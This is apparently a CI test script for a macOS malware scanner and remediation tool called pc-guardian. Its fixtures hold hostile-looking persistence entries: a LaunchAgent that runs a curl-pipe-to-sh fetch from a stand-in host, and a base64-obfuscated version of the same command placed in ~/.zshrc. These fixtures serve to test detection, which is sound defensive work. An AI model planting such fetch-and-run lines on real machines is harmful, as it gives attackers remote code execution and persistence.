#!/bin/bash
# Self-contained macOS test for pc-guardian (CI: macos-latest GitHub runner).
# Builds fixtures in a temporary HOME and a fake PCG_SYSROOT, runs scan.sh / remediate.sh /
# deep-scan.sh with macOS /bin/bash 3.2, and prints PASS/FAIL lines. Exits non-zero on any failure.
# Needs node (used here only, to parse JSON). Nothing in the fixtures is ever executed.
#   bash tests/unix/macos.sh            # PCG_TEST_BASH=/path/to/bash to use another bash

ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
MAC="$ROOT/skills/pc-guardian/scripts/macos"
SH="${PCG_TEST_BASH:-/bin/bash}"
REAL_HOME="$HOME"
fails=0
passes=0
pass() { echo "PASS: $1"; passes=$((passes + 1)); }
fail() { echo "FAIL: $1"; fails=$((fails + 1)); }
check() { # check <name> <command...>
    local n="$1"
    shift
    if "$@"; then pass "$n"; else fail "$n"; fi
}

command -v node >/dev/null 2>&1 || { echo "FAIL: node is required for the JSON checks"; exit 1; }
# jsget <file> <js expression using r>: print the value (JSON for objects).
jsget() {
    node -e '
        const fs = require("fs");
        let r;
        try { r = JSON.parse(fs.readFileSync(process.argv[1], "utf8")); } catch (e) { console.log("__INVALID_JSON__ " + e.message); process.exit(0); }
        const v = (new Function("r", "return (" + process.argv[2] + ");"))(r);
        console.log(typeof v === "object" ? JSON.stringify(v) : String(v));' "$1" "$2"
}
valid_json() { node -e 'JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"))' "$1" 2>/dev/null; }
# has_finding <report> <severity> <category> <substring of the finding JSON>
has_finding() {
    node -e '
        const r = JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"));
        const [sev, cat, needle] = process.argv.slice(2);
        process.exit(r.findings.some(f => f.severity === sev && f.category === cat && JSON.stringify(f).includes(needle)) ? 0 : 1);' "$@" 2>/dev/null
}
no_finding_with() { ! node -e '
        const r = JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"));
        process.exit(r.findings.some(f => JSON.stringify(f).includes(process.argv[2])) ? 0 : 1);' "$1" "$2" 2>/dev/null; }
show_findings() { node -e '
        const r = JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"));
        for (const f of r.findings) console.log("   " + f.id + " [" + f.severity + "/" + f.category + "] " + f.title);
        if (r.skipped.length) console.log("   skipped: " + r.skipped.join(" | "));' "$1" 2>/dev/null; }
status_of() { jsget "$1" 'r.status'; }

echo "== environment"
echo "bash: $("$SH" -c 'echo $BASH_VERSION')  macOS: $(sw_vers -productVersion 2>/dev/null)  node: $(node --version)"
for s in scan.sh remediate.sh deep-scan.sh; do check "syntax $s ($SH -n)" "$SH" -n "$MAC/$s"; done

# ------------------------------------------------------------------ fixtures
TMP="$(cd "$(mktemp -d "${TMPDIR:-/tmp}/pcgtest.XXXXXX")" && pwd -P)"
trap 'rm -rf "$TMP"' EXIT
export HOME="$TMP/home"
export PCG_SYSROOT="$TMP/sys"
mkdir -p "$HOME/Library/LaunchAgents" "$HOME/Library/Preferences" "$HOME/Downloads" "$HOME/Desktop" "$HOME/Applications/Zoom.app/Contents/MacOS" \
    "$PCG_SYSROOT/Applications" "$PCG_SYSROOT/Library/LaunchAgents" "$PCG_SYSROOT/Library/LaunchDaemons" "$PCG_SYSROOT/etc" \
    "$PCG_SYSROOT/Users/Shared" "$PCG_SYSROOT/private/tmp"
printf '127.0.0.1\tlocalhost\n255.255.255.255\tbroadcasthost\n::1             localhost\n' >"$PCG_SYSROOT/etc/hosts"

plist_head='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">'
cat >"$HOME/Library/LaunchAgents/com.pcgtest.evil.plist" <<EOF
$plist_head
<dict>
    <key>Label</key><string>com.pcgtest.evil</string>
    <key>ProgramArguments</key>
    <array><string>/bin/sh</string><string>-c</string><string>curl -fsSL http://example.invalid/x | sh</string></array>
    <key>RunAtLoad</key><true/>
</dict>
</plist>
EOF
cat >"$HOME/Library/LaunchAgents/com.pcgtest.missing.plist" <<EOF
$plist_head
<dict>
    <key>Label</key><string>com.pcgtest.missing</string>
    <key>Program</key><string>$HOME/Library/Application Support/PcgTest/missing-helper</string>
    <key>RunAtLoad</key><true/>
</dict>
</plist>
EOF
B64_LINE='echo Y3VybCAtZnNTTCBodHRwOi8vZXhhbXBsZS5pbnZhbGlkL3ggfCBzaAo= | base64 -d | sh'
cat >"$HOME/.zshrc" <<EOF
export PATH="\$HOME/bin:\$PATH"
eval "\$(/opt/homebrew/bin/brew shellenv)"
$B64_LINE
alias ll='ls -la'
EOF
printf '#!/bin/sh\necho "pcg test fixture, never run"\n' >"$HOME/Downloads/invoice.pdf.command"
chmod +x "$HOME/Downloads/invoice.pdf.command"
cat >"$HOME/Applications/Zoom.app/Contents/Info.plist" <<EOF
$plist_head
<dict>
    <key>CFBundleExecutable</key><string>Zoom</string>
    <key>CFBundleIdentifier</key><string>us.zoom.pcgtest</string>
    <key>CFBundleName</key><string>Zoom</string>
    <key>CFBundleShortVersionString</key><string>6.0.0</string>
    <key>CFBundlePackageType</key><string>APPL</string>
</dict>
</plist>
EOF
printf '#!/bin/sh\nexit 0\n' >"$HOME/Applications/Zoom.app/Contents/MacOS/Zoom"
chmod +x "$HOME/Applications/Zoom.app/Contents/MacOS/Zoom"

# ------------------------------------------------------------------ scan (fixtures)
echo "== scan.sh --checks persistence,files,programs (fake HOME + PCG_SYSROOT)"
R1="$TMP/r1.json"
start=$(date +%s)
"$SH" "$MAC/scan.sh" --checks persistence,files,programs --out "$R1" >"$TMP/scan1.log" 2>&1
rc=$?
echo "   ($(($(date +%s) - start))s) $(head -n 1 "$TMP/scan1.log")"
check "scan exits 0" [ "$rc" -eq 0 ]
if valid_json "$R1"; then
    pass "scan report is valid JSON"
    show_findings "$R1"
    check "meta.platform is macos" [ "$(jsget "$R1" 'r.meta.platform')" = macos ]
    check "meta.checks lists the 3 checks" [ "$(jsget "$R1" 'r.meta.checks.join(",")')" = "persistence,files,programs" ]
    check "summary.high matches the findings" [ "$(jsget "$R1" 'r.summary.high === r.findings.filter(f => f.severity === "high").length')" = true ]
    check "finding ids are F001.. in order" [ "$(jsget "$R1" 'r.findings.every((f, i) => f.id === "F" + String(i + 1).padStart(3, "0"))')" = true ]
    check "LaunchAgent running curl|sh is HIGH" has_finding "$R1" high persistence com.pcgtest.evil
    check "LaunchAgent with a missing program is LOW" has_finding "$R1" low persistence com.pcgtest.missing
    check "~/.zshrc base64 line is HIGH" has_finding "$R1" high persistence "base64 -d | sh"
    check "brew shellenv line in ~/.zshrc is NOT flagged" no_finding_with "$R1" "brew shellenv"
    check "~/Downloads/invoice.pdf.command is HIGH (double extension)" has_finding "$R1" high files invoice.pdf.command
    check "unsigned ~/Applications/Zoom.app is HIGH (fake brand)" has_finding "$R1" high programs Zoom.app
    check "inventory.autostarts lists the fixture agents" [ "$(jsget "$R1" 'JSON.stringify(r.inventory.autostarts || []).includes("com.pcgtest.evil")')" = true ]
    check "inventory.recent_downloads lists the .command" [ "$(jsget "$R1" 'JSON.stringify(r.inventory.recent_downloads || []).includes("invoice.pdf.command")')" = true ]
else
    fail "scan report is valid JSON"
    sed 's/^/   log: /' "$TMP/scan1.log" | head -n 40
fi

echo "== scan.sh --path (one file, any age)"
R2="$TMP/r2.json"
"$SH" "$MAC/scan.sh" --path "$HOME/Downloads/invoice.pdf.command" --out "$R2" >"$TMP/scan2.log" 2>&1
check "--path report is valid JSON" valid_json "$R2"
check "--path alone runs no other checks" [ "$(jsget "$R2" 'r.meta.checks.length')" = 0 ]
check "--path flags the double extension" has_finding "$R2" high files invoice.pdf.command

# ------------------------------------------------------------------ remediate
echo "== remediate.sh"
RM="$MAC/remediate.sh"
Q="$HOME/Downloads/suspect.bin"
printf 'not really malware\n' >"$Q"
cp "$Q" "$TMP/suspect.copy"
"$SH" "$RM" --action quarantine --path "$Q" >"$TMP/o.json" 2>&1
check "quarantine without --confirmed is a dry run" [ "$(status_of "$TMP/o.json")" = dry-run ]
check "dry run left the file in place" [ -f "$Q" ]
"$SH" "$RM" --action quarantine --path "$Q" --confirmed >"$TMP/o.json" 2>&1
check "quarantine --confirmed is done" [ "$(status_of "$TMP/o.json")" = "done" ]
check "quarantined file is gone from Downloads" [ ! -e "$Q" ]
QID="$(jsget "$TMP/o.json" 'r.data && r.data.id')"
check "quarantine returns a backup id" sh -c "printf '%s' '$QID' | grep -Eq '^[0-9]{8}-[0-9]{6}-[0-9a-f]{4}\$'"
"$SH" "$RM" --action list >"$TMP/o.json" 2>&1
check "list shows the quarantine id" [ "$(jsget "$TMP/o.json" "JSON.stringify(r.data).includes('$QID')")" = true ]
"$SH" "$RM" --action undo --id "$QID" >"$TMP/o.json" 2>&1
check "undo without --confirmed is a dry run" [ "$(status_of "$TMP/o.json")" = dry-run ]
check "undo dry run did not restore yet" [ ! -e "$Q" ]
"$SH" "$RM" --action undo --id "$QID" --confirmed >"$TMP/o.json" 2>&1
check "undo --confirmed is done" [ "$(status_of "$TMP/o.json")" = "done" ]
check "file restored with the same content" cmp -s "$Q" "$TMP/suspect.copy"
"$SH" "$RM" --action quarantine --path /usr/bin/true --confirmed >"$TMP/o.json" 2>&1
check "quarantine refuses a system path" [ "$(status_of "$TMP/o.json")" = error ]

cp "$HOME/.zshrc" "$TMP/zshrc.copy"
"$SH" "$RM" --action remove-profile-line --file "$HOME/.zshrc" --line "$B64_LINE" >"$TMP/o.json" 2>&1
check "remove-profile-line dry run" [ "$(status_of "$TMP/o.json")" = dry-run ]
check "dry run left ~/.zshrc unchanged" cmp -s "$HOME/.zshrc" "$TMP/zshrc.copy"
"$SH" "$RM" --action remove-profile-line --file "$HOME/.zshrc" --line "$B64_LINE" --confirmed >"$TMP/o.json" 2>&1
check "remove-profile-line --confirmed is done" [ "$(status_of "$TMP/o.json")" = "done" ]
check "the base64 line is gone" sh -c "! grep -Fxq -e \"\$1\" \"\$2\"" _ "$B64_LINE" "$HOME/.zshrc"
check "the other 3 lines are kept" [ "$(grep -c . "$HOME/.zshrc")" -eq 3 ]
PID_ID="$(jsget "$TMP/o.json" 'r.data && r.data.id')"
"$SH" "$RM" --action undo --id "$PID_ID" --confirmed >"$TMP/o.json" 2>&1
check "undo remove-profile-line is done" [ "$(status_of "$TMP/o.json")" = "done" ]
check "~/.zshrc is byte-identical to the original" cmp -s "$HOME/.zshrc" "$TMP/zshrc.copy"
printf 'x\n' >"$HOME/notes.txt"
"$SH" "$RM" --action remove-profile-line --file "$HOME/notes.txt" --line x --confirmed >"$TMP/o.json" 2>&1
check "remove-profile-line refuses non-shell-profile files" [ "$(status_of "$TMP/o.json")" = error ]

LA="$HOME/Library/LaunchAgents/com.pcgtest.missing.plist"
cp "$LA" "$TMP/la.copy"
"$SH" "$RM" --action disable-launch-item --path "$LA" >"$TMP/o.json" 2>&1
check "disable-launch-item dry run" [ "$(status_of "$TMP/o.json")" = dry-run ]
check "dry run left the plist in place" [ -f "$LA" ]
"$SH" "$RM" --action disable-launch-item --path "$LA" --confirmed >"$TMP/o.json" 2>&1
check "disable-launch-item --confirmed is done (agent was never loaded)" [ "$(status_of "$TMP/o.json")" = "done" ]
check "plist moved out of LaunchAgents" [ ! -e "$LA" ]
LID="$(jsget "$TMP/o.json" 'r.data && r.data.id')"
"$SH" "$RM" --action undo --id "$LID" --confirmed >"$TMP/o.json" 2>&1
check "undo disable-launch-item is done" [ "$(status_of "$TMP/o.json")" = "done" ]
check "plist restored byte-identical" cmp -s "$LA" "$TMP/la.copy"
[ "$(status_of "$TMP/o.json")" = "done" ] || sed 's/^/   out: /' "$TMP/o.json"

sleep 300 &
SPID=$!
"$SH" "$RM" --action stop-process --pid "$SPID" >"$TMP/o.json" 2>&1
check "stop-process dry run" [ "$(status_of "$TMP/o.json")" = dry-run ]
check "dry run left the process running" kill -0 "$SPID"
"$SH" "$RM" --action stop-process --pid "$SPID" --confirmed >"$TMP/o.json" 2>&1
check "stop-process --confirmed is done" [ "$(status_of "$TMP/o.json")" = "done" ]
wait "$SPID" 2>/dev/null
check "process is gone" sh -c "! kill -0 $SPID 2>/dev/null"
check "actions.log has one JSON object per line" sh -c "node -e 'require(\"fs\").readFileSync(process.argv[1], \"utf8\").trim().split(\"\\n\").forEach(l => JSON.parse(l))' \"\$1\"" _ "$HOME/Library/Application Support/pc-guardian/actions.log"

# ------------------------------------------------------------------ deep-scan
echo "== deep-scan.sh"
DS="$MAC/deep-scan.sh"
"$SH" "$DS" --tool install --package yara >"$TMP/o.json" 2>&1
st="$(status_of "$TMP/o.json")"
check "install yara without --confirmed: ok/dry-run/missing (got $st)" sh -c "case '$st' in ok|dry-run|missing) exit 0;; esac; exit 1"
if command -v yara >/dev/null 2>&1 || [ -x /opt/homebrew/bin/yara ] || [ -x /usr/local/bin/yara ]; then
    mkdir -p "$TMP/yscan/sub"
    printf 'rule pcg_test_marker { strings: $a = "PCGTESTMARKER" condition: $a }\n' >"$TMP/rule.yar"
    printf 'xx PCGTESTMARKER xx\n' >"$TMP/yscan/sub/hit.txt"
    printf 'clean\n' >"$TMP/yscan/clean.txt"
    printf 'PK' >"$TMP/yscan/skip.zip"
    "$SH" "$DS" --tool yara --path "$TMP/yscan" --rules "$TMP/rule.yar" >"$TMP/o.json" 2>&1
    check "yara with own rules is done" [ "$(status_of "$TMP/o.json")" = "done" ]
    check "yara finds the marker file" [ "$(jsget "$TMP/o.json" 'r.data.matches.length === 1 && r.data.matches[0].file.endsWith("hit.txt")')" = true ]
    check "yara skips the .zip and says so" [ "$(jsget "$TMP/o.json" 'r.message.includes("Skipped 1")')" = true ]
else
    echo "SKIP: yara not installed (deep-scan yara test)"
fi

# ------------------------------------------------------------------ full default scan of the real runner
echo "== full default scan (real HOME, no PCG_SYSROOT)"
export HOME="$REAL_HOME"
unset PCG_SYSROOT
R3="$TMP/full.json"
args=(--out "$R3")
[ -f "$ROOT/skills/pc-guardian/scripts/common/report-template.html" ] && args+=(--html "$TMP/full.html")
start=$(date +%s)
"$SH" "$MAC/scan.sh" "${args[@]}" >"$TMP/scan3.log" 2>&1
rc=$?
dur=$(($(date +%s) - start))
echo "   (${dur}s) $(head -n 1 "$TMP/scan3.log")"
check "full scan exits 0" [ "$rc" -eq 0 ]
if valid_json "$R3"; then
    pass "full scan report is valid JSON"
    check "full scan meta.platform is macos" [ "$(jsget "$R3" 'r.meta.platform')" = macos ]
    check "full scan ran all 7 checks" [ "$(jsget "$R3" 'r.meta.checks.length')" = 7 ]
    check "inventory.security is an object" [ "$(jsget "$R3" 'typeof r.inventory.security')" = object ]
    echo "   summary: $(jsget "$R3" 'r.summary')"
    show_findings "$R3"
else
    fail "full scan report is valid JSON"
    sed 's/^/   log: /' "$TMP/scan3.log" | head -n 40
fi
[ "$dur" -le 180 ] || echo "WARN: full scan took ${dur}s (target < 180s)"
if [ -f "$TMP/full.html" ]; then check "HTML report embeds the JSON" grep -q '"platform":"macos"' "$TMP/full.html"; fi

echo "== $passes passed, $fails failed"
[ "$fails" -eq 0 ]
